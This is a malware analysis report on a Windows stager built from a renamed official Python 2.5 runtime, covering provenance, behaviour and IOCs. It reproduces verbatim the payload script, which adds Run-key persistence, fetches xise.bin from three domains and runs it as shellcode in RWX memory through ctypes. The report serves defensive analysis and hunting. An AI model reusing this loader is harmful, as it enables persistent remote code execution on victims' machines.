# system.exe — reverse-engineering report

Case directory: `D:\Documents\REA` (`system.exe`, `python25.dll`, `msvcr71.dll`, `DLLs/`, `Lib/`, `nb.py`, `z.zip`)
Analysis date: 2026-12-12
Evidence basis: shipped bytes, official reference artifacts from python.org, and controlled execution of the shipped interpreter only. `nb.py` was never executed. The C2 domains were not contacted.

## Verdict

The package is a **first-stage stager built from an unmodified official CPython 2.5.0 AMD64 runtime**.
`system.exe` is byte-identical to the official `pythonw.exe` from `python-2.5.amd64.msi` (renamed, so it runs
without a console window). Every shipped native binary and every shipped standard-library `.py` file is
byte-identical to that official installer's content. The only non-official components are:

1. `nb.py` — the payload script (1,090 bytes, 41 lines, no obfuscation), and
2. a standalone `ctypes 1.0.2` win64 package dropped into `Lib/site-packages/` (not included in the 2.5.0 AMD64 MSI).

`nb.py` installs `HKCU\...\Run` persistence pointing at `C:\ProgramData\Py\system.exe C:\ProgramData\Py\nb.py`,
then starts three threads that repeatedly download `xise.bin` from three domains, allocate it RWX with
`VirtualAlloc`, copy it in with `memmove`, and call it in-process with `ctypes.CFUNCTYPE`. The second stage
(`xise.bin`) is not present in the package and was not obtained, so its functionality is **unknown**.

## Artifact inventory

| File | Bytes | SHA-256 | mtime (UTC) | Role |
|---|---|---|---|---|
| `system.exe` | 25,088 | `d4d4b20842d23027f3b76084cb3ae15139b94a4bf5be83287e3914e1e44271d0` | 2006-09-19T06:05:56 | official `pythonw.exe` (AMD64), renamed |
| `python25.dll` | 2,708,480 | `bf147f31d831ee13f867bf8db5bc17ab3fc5e6d71fbd7aa9fcc3e8c94448bd4a` | 2006-09-19T06:05:40 | CPython 2.5.0 core, official |
| `msvcr71.dll` | 348,160 | `8094af5ee310714caebccaeee7769ffb08048503ba478b879edfef5f1a24fefe` | 2003-02-21T00:42:22 | x86 VC7.1 CRT, official installer content |
| `DLLs/_socket.pyd` | 55,296 | `eed3a2b08d4a37ee4395fdec09d4c8a5ad76392f73ff7b53dbc4c0dada64d863` | 2006-09-19T06:06:18 | WinSock2 extension, official |
| `DLLs/_ssl.pyd` | 829,952 | `6a58f12d0b5194167a4bc06e376fc9b63cc499658ddd925e1a4edcfa0f2fe740` | 2006-09-19T06:06:16 | OpenSSL statically linked, official |
| `DLLs/_hashlib.pyd` | 387,072 | `086f492c600bea8d708d0d6574fa8febed596544ee2406cb0e80a7fd3f48309a` | 2006-09-19T06:06:16 | OpenSSL digest backend, official |
| `DLLs/unicodedata.pyd` | 475,136 | `e6e87596d999e4172fd1b2eda53646e43aba43bcb23083dbf638b73dd1073e93` | 2006-09-19T06:05:52 | Unicode database, official |
| `Lib/site-packages/_ctypes.pyd` | 107,008 | `7691f0ed13272fe3af7fc06edf7eda7f1898530b11fbcc1134da2a2f7a357769` | 2007-05-15T08:24:20 | ctypes 1.0.2, win64 build |
| `Lib/site-packages/ctypes/__init__.py` | 16,900 | `0baf4093ff6dc9402016453e3d6eb7d892498cbe60af4eb005e18227a5434267` | 2007-05-15 | ctypes 1.0.2 package (`__version__ = "1.0.2"`) |
| `Lib/site-packages/ctypes/_endian.py` | 2,101 | `69417f5bac2a3a853561374fb13094269300c7832e373af2157190c948d36e46` | 2007-05-15 | ctypes helper |
| `nb.py` | 1,090 | `a03d79092dd895945aefa95d8e8f7fd83e843ec44a16e7abe41ad8c07ccbd1fe` | 2026-10-29T20:11:12 | payload script (CRLF, no BOM) |
| `z.zip` | 2,671,669 | `0bd4494d83afdd9a7785350a1843764f95137455650c3ed9adb9e8666e24657f` | 2026-12-05T11:32:22 | repack of the same tree (143 entries) |

`z.zip` passes a zip CRC test; the copies of `system.exe`, `python25.dll`, `msvcr71.dll`, `nb.py` inside it are
byte-identical to the files on disk. It adds no extra payload.

## Provenance (verified against the official installer)

Reference: `https://www.python.org/ftp/python/2.5/python-2.5.amd64.msi`
SHA-256 `3619c635ebd56461696cc5e3dfaa26617cae20a2fa8af026dbafe3f5e7e66ea7`, extracted with
`msiexec /a` to a local admin image.

| Local file | Byte-identical to official MSI file |
|---|---|
| `system.exe` | `pythonw.exe` — **exact match** |
| `python25.dll` | `python25.dll` — exact match |
| `DLLs/_socket.pyd` | `DLLs/_socket.pyd` — exact match |
| `DLLs/_ssl.pyd` | `DLLs/_ssl.pyd` — exact match |
| `DLLs/_hashlib.pyd` | `DLLs/_hashlib.pyd` — exact match |
| `DLLs/unicodedata.pyd` | `DLLs/unicodedata.pyd` — exact match |
| `msvcr71.dll` | `msvcr71.dll` — exact match |

`python25.dll` also carries the official build identity: version resource `Company=Python Software Foundation`,
`Product=Python`, `FileVersion=2.5`; embedded strings `$Revision: 51908 $` and
`svn+ssh://pythondev@svn.python.org/python/tags/r25/...`; import of `MSVCRT.dll` (matches the official AMD64 build).

Running the shipped interpreter (controlled, local, no network) reports:

```
2.5 (r25:51908, Sep 19 2006, 10:05:36) [MSC v.1400 64 bit (AMD64)]
```

### Standard library

- 85 shipped `Lib` files also exist in the official MSI `Lib` tree; **85/85 are byte-identical** (0 differing).
- 37 `.pyc` files are not in the official image; each carries the Python 2.5 pyc magic `b3 f2 0d 0a` and an embedded
  source mtime equal to the shipped source file's mtime, i.e. compiled from exactly these sources.
- The 1,018 official `Lib` files that are not shipped were pruned (for example `subprocess.py`, `zipfile.py`,
  `select.pyd` counterpart modules, `py_compile.py`, `SocketServer.py`, `Queue.py`).
- Net effect: the Python tree is a curated subset chosen to satisfy `nb.py`'s import graph, not a modified runtime.

Note on `ssl`: Python 2.5 has no `Lib/ssl.py` (the `ssl` module arrived in 2.6); the official 2.5.0 install does not
contain it either. `_ssl.pyd` provides `socket.ssl` and is otherwise unused here.

### ctypes 1.0.2

`Lib/site-packages/ctypes/__init__.py` declares `__version__ = "1.0.2"`; `_ctypes.pyd` embeds `1.0.2`.
Files are dated 2007-05-15, the release date of `ctypes-1.0.2-AMD64.zip` (SourceForge `ctypes-win64/1.0.2-win64`),
use the standalone package's `site-packages` layout (not the stdlib layout), are absent from the official
python-2.5.0 AMD64 MSI, and differ from the later Python 2.5.4 stdlib ctypes sources.
**Provenance is an inference** because the SourceForge archive returns HTTP 403 to this analysis host; the exact
package bytes were not independently matched. All observations above are consistent with ctypes 1.0.2 win64.

### msvcr71.dll nuance

`msvcr71.dll` is x86 and none of the x64 binaries import it (`system.exe`, `python25.dll`, and all `.pyd` files import
`MSVCRT.dll`). It is nevertheless part of the official AMD64 MSI content (exact hash match), so it is not an artifact
added by the packer. It is functionally unused by the x64 execution path.

## Launcher anatomy (`system.exe`)

- PE32+ **AMD64**, Windows **GUI** subsystem (no console), 25,088 bytes, entry RVA `0x10A0`, sections `.text .rdata .data .pdata .rsrc`.
- No version resource.
- Imports: `python25.dll!Py_Main`, `MSVCRT.dll` CRT startup, `KERNEL32.dll!GetStartupInfoA` only.
- Static scan of the import address table shows the stub structure: `call [python25.dll!Py_Main]` at `.text+0x017`,
  `jmp [python25.dll!Py_Main]` at `.text+0x022`, `call [KERNEL32.dll!GetStartupInfoA]` at `.text+0x0CE`, wrapped in normal
  MSVCRT startup (`__getmainargs`, `__set_app_type`, `__setusermatherr`, `_initterm`, `atexit` plumbing).
- Resources: two icon types plus an `RT_GROUP_ICON` group with seven images — the stock pythonw icon set.
- Because the process is GUI-subsystem, `lpCmdLine` is parsed from `GetStartupInfoA`; the interpreter gets no console,
  so `print`/traceback output goes nowhere. Errors are effectively silent.

The launcher adds no logic of its own; its exact byte equality with the official `pythonw.exe` makes anything beyond
this designation unnecessary. (The REA Ghidra provider is not configured on this host, so native decompilation was not
run; every launcher claim above comes from direct PE parsing of the shipped bytes and the hash match.)

## Runtime composition

Shipped natives: CPython 2.5.0 core + `_socket`, `_ssl`, `_hashlib`, `unicodedata` + ctypes 1.0.2 (`Lib/site-packages`).
The official AMD64 install also ships `select.pyd`, `winsound.pyd`, `bz2.pyd`, `pyexpat.pyd`, `_sqlite3.pyd`,
`_tkinter.pyd`, `_msi.pyd`, `_bsddb.pyd`, `_testcapi.pyd`, `_elementtree.pyd`; none of those are present here.
Runtime test (executing the shipped interpreter with a benign local script) shows the following import cleanly:
`ctypes`, `_winreg`, `socket`, `hashlib`, `urllib2`, `httplib`, `cookielib`, `email`, `logging`, `threading`,
`popen2`, `struct`, `tempfile`, `optparse`, `getopt`, `random`, `site`. `import select` fails because `select.pyd`
is not shipped; `nb.py` does not use `select`, so this does not affect the payload. `py_compile` is also not shipped.

## Payload script (`nb.py`)

Full source (CRLF line endings; reproduced verbatim):

```python
import ctypes, urllib2, threading, time, socket, _winreg


k = _winreg.CreateKey(_winreg.HKEY_CURRENT_USER, r'Software\Microsoft\Windows\CurrentVersion\Run')
try:
    _winreg.QueryValueEx(k, 'system')
except WindowsError:
    _winreg.SetValueEx(k, 'system', 0, _winreg.REG_SZ, r'C:\ProgramData\Py\system.exe C:\ProgramData\Py\nb.py')
_winreg.CloseKey(k)


socket.setdefaulttimeout(10)

alloc = ctypes.windll.kernel32.VirtualAlloc
alloc.restype = ctypes.c_void_p

def load(url):
    while 1:
        try:
            data = urllib2.urlopen(url).read()
            if not data:
                raise IOError

            addr = alloc(None, len(data), 0x3000, 0x40)
            if not addr:
                raise MemoryError

            ctypes.memmove(addr, data, len(data))
            ctypes.CFUNCTYPE(None)(addr)()
            return
        except:
            time.sleep(1)

for url in (
    'http://ivvnn.com/xise.bin',
    'http://ivvnn.org/xise.bin',
    'http://coccocc.com/xise.bin'
):
    threading.Thread(target=load, args=(url,)).start()
```

Line-by-line:

| Lines | Effect |
|---|---|
| 1 | Imports: `ctypes` (memory/FFI), `urllib2` (HTTP), `threading`, `time`, `socket`, `_winreg` (persistence). All present in the kit. |
| 4-9 | Opens/creates `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`; if value `system` does not exist, writes `REG_SZ` = `C:\ProgramData\Py\system.exe C:\ProgramData\Py\nb.py`. Runs once per execution, needs no elevation, survives reboot. Value is only written when absent (existing value is never corrected). |
| 14 | Global socket timeout 10 s, applied to every socket in the process. |
| 16-17 | Resolves `kernel32!VirtualAlloc`; return type set to pointer so the address is not truncated. |
| 19-34 | Per-URL worker: infinite retry loop. `urlopen(url).read()`; empty body raises; `VirtualAlloc(None, len, 0x3000, 0x40)` = `MEM_COMMIT|MEM_RESERVE`, `PAGE_EXECUTE_READWRITE`; failure raises; `memmove` copies the payload; `ctypes.CFUNCTYPE(None)(addr)()` calls the buffer as an x64 function with no arguments. Bare `except:` sleeps 1 s and retries forever. `return` only executes if the shellcode returns. |
| 36-41 | Starts three non-daemon threads, one per domain. Python's exit handler waits for non-daemon threads, so the host process stays alive for as long as any worker keeps retrying (indefinitely if the C2 is unreachable) or the stage-2 code keeps running. |

Behavioral consequences:

- Stage 2 must be **position-independent x64 machine code**. There is no PE loading, no relocations, no imports resolved on
  its behalf; it executes inside the Python process with the runtime's loaded modules (`kernel32`, `ws2_32`, `msvcrt`,
  `python25.dll`, ...) available.
- No User-Agent is set, so HTTP requests carry urllib2's default `User-Agent: Python-urllib/2.5` — a useful network signature.
- Traffic is plain HTTP (no TLS), three GETs of `/xise.bin`, one per domain, repeated roughly every 1 s per thread while
  failing (plus up to the 10 s timeout per attempt).
- No obfuscation, packing, anti-VM, anti-debug, privilege check, or self-deletion anywhere in `nb.py`. The stealth comes
  only from the GUI-subsystem interpreter (no window, no console) and an innocuous process name.
- Deployment path inferred from the Run value: `C:\ProgramData\Py\` containing `system.exe`, `nb.py`, `python25.dll`,
  `Lib\`, `DLLs\`. The analyzed copy lives in `D:\Documents\REA`; the Run value has not been fired on the analyzed host.

## Capability summary

| Capability | Status |
|---|---|
| Persistence | Yes, `HKCU` Run key, no elevation |
| Download | Yes, plain HTTP from 3 domains |
| In-memory execution | Yes, RWX `VirtualAlloc` + direct x64 call |
| File drops by stage 1 | None |
| Obfuscation / packing | None in `nb.py`; runtime is stock |
| Privilege escalation | None |
| Credential access / data theft | Not in this stage |
| Actual functionality | In `xise.bin` — **unknown, not captured** |

## IOCs

Network:

- `http://ivvnn.com/xise.bin`
- `http://ivvnn.org/xise.bin`
- `http://coccocc.com/xise.bin`
- HTTP `User-Agent: Python-urllib/2.5` retrieving `/xise.bin`

Host:

- Directory `C:\ProgramData\Py\` with `system.exe`, `nb.py`, `python25.dll`, `Lib\`, `DLLs\`
- Registry value `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` name `system`, data
  `C:\ProgramData\Py\system.exe C:\ProgramData\Py\nb.py`
- Process named `system.exe` (GUI, no console) with `python25.dll` loaded

Hashes (the payload-specific ones; the runtime hashes below are benign official binaries and are **not** malicious IOCs by
themselves — they match every legitimate Python 2.5.0 AMD64 install):

- `nb.py` = `a03d79092dd895945aefa95d8e8f7fd83e843ec44a16e7abe41ad8c07ccbd1fe`
- `z.zip` = `0bd4494d83afdd9a7785350a1843764f95137455650c3ed9adb9e8666e24657f`
- `Lib/site-packages/_ctypes.pyd` = `7691f0ed13272fe3af7fc06edf7eda7f1898530b11fbcc1134da2a2f7a357769`
- `system.exe` = `d4d4b20842d23027f3b76084cb3ae15139b94a4bf5be83287e3914e1e44271d0` (= official `pythonw.exe`)
- `python25.dll` = `bf147f31d831ee13f867bf8db5bc17ab3fc5e6d71fbd7aa9fcc3e8c94448bd4a` (= official)

Hunting: the reliable signals are the Run-value command line, the `C:\ProgramData\Py` layout, a renamed `pythonw.exe`
executing `nb.py`, and DNS/HTTP to the three domains. Runtime hashes alone are not indicators.

## Verification log

| Check | Result |
|---|---|
| SHA-256 of all artifacts | Recorded above |
| Official MSI download + admin extraction | `msiexec /a` exit 0; 1,103 `Lib` files + full `DLLs` |
| Binary byte comparison vs MSI | 7/7 exact matches (incl. `system.exe` = `pythonw.exe`) |
| `Lib` `.py` comparison vs MSI | 85 common files, 0 differing |
| `.pyc` headers | 39 files, magic `b3f20d0a`, source mtime matches in every case |
| `z.zip` integrity | CRC test passes; key members byte-identical to disk |
| Interpreter run, version | `2.5 (r25:51908, Sep 19 2006, 10:05:36) [MSC v.1400 64 bit (AMD64)]` |
| Interpreter run, imports | `ctypes`, `_winreg`, `socket`, `hashlib`, `urllib2`, `httplib`, `cookielib`, `email`, `logging`, `threading`, `popen2`, `struct`, `tempfile`, `optparse`, `getopt`, `random`, `site` all OK; `select` fails (not shipped, not needed) |
| `nb.py` syntax under shipped interpreter | compiles OK via builtin `compile()` (`py_compile` not shipped) |
| `nb.py` execution | **not executed** |
| C2 contact | **not contacted** |
| Host state | No `system` Run value; `C:\ProgramData\Py` does not exist — analyzed host is clean |

Limitations: REA's Ghidra provider is not configured on this host, so no native decompilation was produced; launcher
conclusions rest on PE parsing plus byte equality with the official `pythonw.exe`. ctypes 1.0.2 provenance is inferred
because SourceForge refused the archive download. The analyzed `msvcr71.dll` is official but unused by the x64 path.

## Open questions and next steps

1. **Second stage (`xise.bin`) — unknown.** Obtain it only in an isolated analysis VM:
   - snapshot VM, host-only network, map the three domains to a sinkhole (INetSim or a local HTTP server serving a
     captured body) or capture via a proxy;
   - reproduce the deployment layout under `C:\ProgramData\Py\` and run `system.exe nb.py` exactly as the Run value
     would;
   - capture the GET, store `xise.bin`, hash it, then analyse: magic (`MZ`/ELF/raw shellcode), architecture (must be
     x64 PIC), imports/API resolution, C2 configuration inside the stage-2 blob.
   Do not request `xise.bin` from an analyst workstation or VPN; the response itself may be targeted or the domains
   may be sinkholed by now.
2. **How this kit is distributed to victims** — unknown. The timestamp gap (runtime 2006, `nb.py` 2026-10-29, zip
   2026-12-05) says the stager was assembled recently from an old official runtime.
3. **Other copies on this host** — checked: none deployed. If the run key appears without `C:\ProgramData\Py`, the
   deployment used different paths than `nb.py` writes; search for `nb.py` and `xise.bin` by content/hash.
